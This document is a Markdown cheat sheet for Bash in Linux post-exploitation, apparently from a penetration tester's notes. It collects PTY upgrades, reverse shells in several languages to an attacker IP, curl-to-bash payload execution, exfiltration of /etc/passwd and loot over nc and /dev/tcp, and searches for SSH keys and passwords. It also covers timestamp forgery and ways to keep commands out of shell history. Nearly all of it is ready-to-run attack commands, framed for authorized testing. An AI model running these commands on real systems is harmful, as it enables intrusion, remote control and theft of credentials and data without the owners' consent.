# Bash

**Tags:** `#bash` `#linux` `#scripting` `#commandline` `#postexploit` `#lolbas`

Essential Bash reference for Linux post-exploitation, enumeration, file transfer, and shell management. Most Linux targets have Bash, but containers and embedded devices often have only `sh` (`dash` or BusyBox). Check with `command -v bash`.

> [!note]
> When you have a limited shell (no TTY, no tab completion, no job control), upgrade first. A proper PTY shell is required for sudo, su, vi, ssh, and interactive programs.

---

## Shell Upgrade / PTY

```bash
# Python PTY (most common)
python3 -c 'import pty; pty.spawn("/bin/bash")'
python -c 'import pty; pty.spawn("/bin/bash")'

# After spawning PTY — get full terminal
# 1. Background the shell: Ctrl+Z
# 2. On attacker:
stty raw -echo; fg
# 3. In shell:
export TERM=xterm
stty rows 40 cols 180     # match your terminal size

# script method (when python unavailable)
script /dev/null -c bash

# socat (best option — full PTY; the target needs socat too)
# Attacker:
socat file:`tty`,raw,echo=0 tcp-listen:9001
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.5:9001
```

---

## Reverse Shells

```bash
# Bash TCP (most common)
bash -i >& /dev/tcp/10.10.14.5/9001 0>&1

# Bash TCP — exec form (replaces the current shell instead of starting a child)
exec bash -i &>/dev/tcp/10.10.14.5/9001 <&1

# File-descriptor form
exec 196<>/dev/tcp/10.10.14.5/9001; sh <&196 >&196 2>&196

# sh + nc (no bash needed; works with OpenBSD nc, which has no -e)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.5 9001 >/tmp/f

# Python
python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect(("10.10.14.5",9001)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call(["/bin/sh","-i"])'

# Perl
perl -e 'use Socket;$i="10.10.14.5";$p=9001;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}'

# Netcat with -e (traditional nc or ncat only)
nc -e /bin/sh 10.10.14.5 9001
```

> [!warning] **`/dev/tcp` is a Bash feature, not a real file**
> `dash` says `Directory nonexistent` and `zsh` says `no such file or directory`. If the injection point runs `/bin/sh`, wrap the command: `bash -c '...'`.

---

## File Transfer

```bash
# Serve files from attacker (Kali)
python3 -m http.server 8001
python3 -m http.server 8001 --bind 10.10.14.5

# Download to target
wget http://10.10.14.5:8001/file -O /tmp/file
curl -fo /tmp/file http://10.10.14.5:8001/file    # -f: fail on a 404 instead of saving the error page
curl -s http://10.10.14.5:8001/file > /tmp/file

# Execute without writing to disk
curl -s http://10.10.14.5:8001/script.sh | bash
wget -qO- http://10.10.14.5:8001/linpeas.sh | bash

# Base64 transfer (when no wget/curl)
# Attacker:
base64 -w 0 file.bin; echo
# Target:
echo "<base64>" | base64 -d > /tmp/file
chmod +x /tmp/file

# SCP (if SSH available)
scp user@10.10.14.5:/path/file /tmp/file
scp /tmp/loot user@10.10.14.5:/home/user/

# nc file transfer
# Attacker receives:
nc -lvnp 9001 > received_file
# Target sends:
nc -w 3 10.10.14.5 9001 < /etc/passwd

# /dev/tcp upload (no nc on the target; you listen with: nc -lvnp 9001 > received_file)
cat /etc/passwd > /dev/tcp/10.10.14.5/9001

# /dev/tcp download (you serve with: nc -lvnp 9001 < file)
cat < /dev/tcp/10.10.14.5/9001 > /tmp/file

# HTTP download with Bash alone (binary safe)
exec 3<>/dev/tcp/10.10.14.5/8001
printf 'GET /file HTTP/1.0\r\nHost: x\r\n\r\n' >&3
sed '1,/^\r$/d' <&3 > /tmp/file; exec 3>&-

# Always compare both ends
md5sum /tmp/file

# Serve from target (exfil)
python3 -m http.server 8002 --directory /tmp/loot/
```

---

## Enumeration One-Liners

```bash
# System info
uname -a
cat /etc/os-release
cat /proc/version
hostname; id; whoami

# Users
cat /etc/passwd | grep -v nologin | grep -v false
getent passwd | awk -F: '$3 >= 1000 {print $1}'
cat /etc/sudoers 2>/dev/null
sudo -l

# SUID binaries (escalation vectors)
find / -perm -u=s -type f 2>/dev/null

# SGID binaries
find / -perm -g=s -type f 2>/dev/null

# Directories YOU can write to (depends on your user and groups)
find / -path /proc -prune -o -writable -type d -print 2>/dev/null

# Directories ANYONE can write to
find / -path /proc -prune -o -perm -0002 -type d -print 2>/dev/null

# Files you can write to
find / \( -path /proc -o -path /sys \) -prune -o -writable -type f -print 2>/dev/null

# Files owned by current user
find / -path /proc -prune -o -user "$(whoami)" -type f -print 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.* /var/spool/cron/
crontab -l

# Processes
ps auxf
ps aux | grep root

# Network
ip a; ip r; ip neigh
ss -tulpn
netstat -tulpn 2>/dev/null
cat /etc/hosts

# Open files / sockets
lsof -i -n -P 2>/dev/null

# Services (systemd)
systemctl list-units --type=service --state=running
ls -la /etc/systemd/system/ /etc/init.d/

# Interesting files
find /home /root /opt /var /tmp -name "*.txt" -o -name "*.log" -o -name "*.conf" -o -name "*.bak" 2>/dev/null
find / -name "id_rsa" -o -name "id_ed25519" 2>/dev/null
find / -name ".bash_history" -o -name ".zsh_history" 2>/dev/null

# Config files with credentials
grep -rIi "password" /etc/ 2>/dev/null          # -I skips binary files
grep -rIil "password" /var/www/ 2>/dev/null     # -l lists file names only
```

> [!warning] **Don't filter with `grep -v proc`**
> It drops every path containing "proc", including `/var/www/processed/`. Use `-path /proc -prune` as above. If you add `-type f` to an `-o` list, put the list in `\( ... \)`, or the test applies only to the last item.

---

## File Operations

```bash
# Read
cat /etc/passwd
less /var/log/auth.log
head -50 file.txt
tail -f /var/log/syslog          # follow live

# Find + grep combo
find /var/www -name "*.php" -exec grep -l "password" {} + 2>/dev/null    # safe with spaces; plain xargs is not

# Archive
tar czf /tmp/loot.tar.gz /home/user/
tar xzf archive.tar.gz -C /tmp/

# Compress single file
gzip -c file > file.gz
gunzip file.gz

# Timestamps — check/modify
stat file.txt
touch -t 202001010000 file.txt   # set timestamp
touch -r /bin/ls file.txt        # copy timestamp from reference file

# Permissions
chmod +x script.sh
chmod 4755 binary                # setuid
chown user:group file
```

---

## Looping Patterns

```bash
# Iterate over a list. "|| [ -n ... ]" keeps a last line that has no newline
while IFS= read -r line || [ -n "$line" ]; do
    echo "Testing: $line"
    # command here </dev/null
done < list.txt

# Port scan without tools. Without the timeout, one filtered port can hang for minutes
for port in 22 80 443 445 3389 8080; do
    timeout 1 bash -c "echo >/dev/tcp/10.10.10.10/$port" 2>/dev/null && echo "$port open"
done

# Subnet ping sweep (a missing reply can also mean ICMP is blocked)
for ip in 10.10.10.{1..254}; do
    ping -c 1 -W 1 $ip &>/dev/null && echo "$ip UP" &
done; wait

# HTTP status for a list of hosts
while IFS= read -r host; do
    echo "[*] $host"
    curl -s -m 5 -o /dev/null -w "%{http_code}\n" "http://$host/"
done < hosts.txt
```

> [!warning] **Loop runs once and stops?**
> The command inside is reading the rest of your list from stdin. `ssh` is the usual cause. Use `ssh -n`, or add `</dev/null` to the command.

---

## Text Processing

```bash
# grep
grep -r "password" /var/www/ --include="*.php"
grep -v "^#" /etc/sudoers              # strip comments
grep -oP '(?<=password=)[^\s]+' file   # extract value (GNU grep only)

# sed
sed 's/old/new/g' file.txt
sed -n '10,20p' file.txt              # print lines 10-20
sed -i 's/ATTACKER_IP/10.10.14.5/g' file.txt   # in-place edit (macOS: sed -i '')

# awk
awk -F: '{print $1,$3}' /etc/passwd   # print fields 1 and 3
awk '{print $NF}' file.txt            # last field
awk 'NR==5' file.txt                  # line 5

# cut
cut -d: -f1 /etc/passwd               # first field by delimiter
cut -d',' -f2,4 data.csv

# sort / uniq
sort file.txt | uniq -c | sort -rn    # count occurrences
cat hashes.txt | sort -u              # deduplicate

# tr
echo "STRING" | tr '[:upper:]' '[:lower:]'
cat file | tr -d '\r'                 # strip Windows CR

# xargs
cat ips.txt | xargs -I{} curl -s http://{}:80/

# tee (write + stdout simultaneously)
./linpeas.sh | tee /tmp/linpeas_out.txt
```

---

## Encode / Decode

```bash
# Base64
echo -n "string" | base64
echo -n "c3RyaW5n" | base64 -d

# URL encode
echo -n "payload" | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.read()))"

# Hex
echo -n "string" | xxd -p
echo "737472696e67" | xxd -p -r
printf 'string' | od -An -tx1 | tr -d ' \n'     # encode without xxd
printf '\x73\x74\x72\n'                        # decode with Bash alone

# MD5 / SHA
echo -n "password" | md5sum
echo -n "password" | sha256sum
md5sum file.bin
```

---

## Scripting Patterns

```bash
# Conditional execution
if command; then echo "success"; else echo "failed"; fi
# "a && b || c" is not if/else: c also runs when b fails

# Check if root
if [ "$(id -u)" -eq 0 ]; then echo "Running as root"; fi

# Check if file exists
[ -f /etc/shadow ] && cat /etc/shadow

# Check if command exists
command -v python3 &>/dev/null && echo "python3 available"

# Background jobs
./tool &
jobs
fg %1
kill %1

# Redirect stderr
command 2>/dev/null
command 2>&1 | tee output.txt

# Subshell
(cd /tmp && ./exploit)

# Here-doc: run several commands remotely
ssh user@host 'bash -s' << 'EOF'
whoami
id
hostname
EOF

# Here-string: feed one string to stdin
base64 -d <<< "c3RyaW5n"
```

### Script Template

Options, cleanup, a function, and up to 20 jobs in parallel:

```bash
#!/usr/bin/env bash
set -uo pipefail
usage() { echo "Usage: $0 -f hosts.txt [-p port]" >&2; exit 1; }
port=80; file=""
while getopts ":f:p:h" opt; do
    case $opt in
        f) file=$OPTARG ;;
        p) port=$OPTARG ;;
        *) usage ;;
    esac
done
[ -r "$file" ] || usage
tmp=$(mktemp); trap 'rm -f "$tmp"' EXIT

check() {
    local host=$1
    if timeout 2 bash -c "echo > /dev/tcp/$host/$port" 2>/dev/null; then
        printf '%s:%s open\n' "$host" "$port"
    fi
}

while IFS= read -r host || [ -n "$host" ]; do
    [ -n "$host" ] || continue
    check "$host" &
    while [ "$(jobs -rp | wc -l)" -ge 20 ]; do sleep 0.1; done
done < "$file" >> "$tmp"
wait
sort -u "$tmp"
```

`set -u` catches misspelled variable names. `set -e` is left out on purpose: it would end the script at the first closed port if you later drop the `if`.

> [!warning] **Variable empty after a loop?**
> `cat file | while ...; do x=1; done` runs the loop in a subshell, so `x` is lost. Use `done < file` instead.

---

## History and Cleanup

```bash
# Keep client passwords out of the target's history file (this session only)
unset HISTFILE

# One command only: start it with a space (needs HISTCONTROL=ignorespace or ignoreboth)
 mysql -u app -p'Secret1'

# Scratch space in memory, gone after a reboot
cd /dev/shm

# What the host recorded about you, for the report timeline
last | head
grep "$(whoami)" /var/log/auth.log          # Debian/Ubuntu; RHEL uses /var/log/secure
journalctl _UID="$(id -u)" --since today
```

> [!warning] **Don't wipe the client's history or logs**
> `history -c` and emptying `~/.bash_history` delete the real user's data and the evidence the blue team needs. Remove only the files you created, and list them in the report.

---

## macOS and Minimal Systems

| Command here | macOS | BusyBox / Alpine |
|---|---|---|
| `base64 -w 0` | `base64 -i file` (no wrapping by default) | `base64 -w 0` works; on very old builds use `base64 file \| tr -d '\n'` |
| `md5sum`, `sha256sum` | `md5`, `shasum -a 256` | Included |
| `ss`, `ip a` | `netstat -an`, `ifconfig` | `netstat`, `ip a` |
| `getent passwd` | `dscl . list /Users` | `cat /etc/passwd` (BusyBox has no `getent`) |
| `systemctl` | `launchctl list` | `rc-status` (Alpine) |
| `ping -W 1` | `-W` is in milliseconds: use `-W 1000` | Seconds |
| `timeout` | Not installed | Included |
| `grep -P`, `find -writable` | Not available | Not available |

Stock macOS Bash is 3.2. Details are in the sibling note below.

---

> [!note] **Lab-checked 2026-12-22** (Bash 5.3 on Kali, over loopback)
> - **Run:** the file searches, every transfer method except SCP (checksums matched), port-scan and list loops, encoding, the Bash and FIFO reverse shells (loopback listener), `script`/`pty.spawn`, the script template, and the `/dev/tcp` errors in `dash` and `zsh`.
> - **BusyBox 1.x:** applet list, `base64`, `grep -P` and `find -writable` checked; Alpine itself was not.
> - **Not run:** the Python, Perl and `nc -e` shells, `socat`, and SCP.
> - **UNTESTED-MACOS:** the macOS column.

> [!note] **See also** — sibling note, same tool from the **interactive-shell / terminal-toolkit** angle (multi-category placement, per DECISIONS D1): [[Tools/Command Shell/Bash|Tools/Command Shell/Bash]] (rbash escape, command-injection obfuscation, history OPSEC, macOS bash-3.2 caveat).

---

*Created: 2026-03-13*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
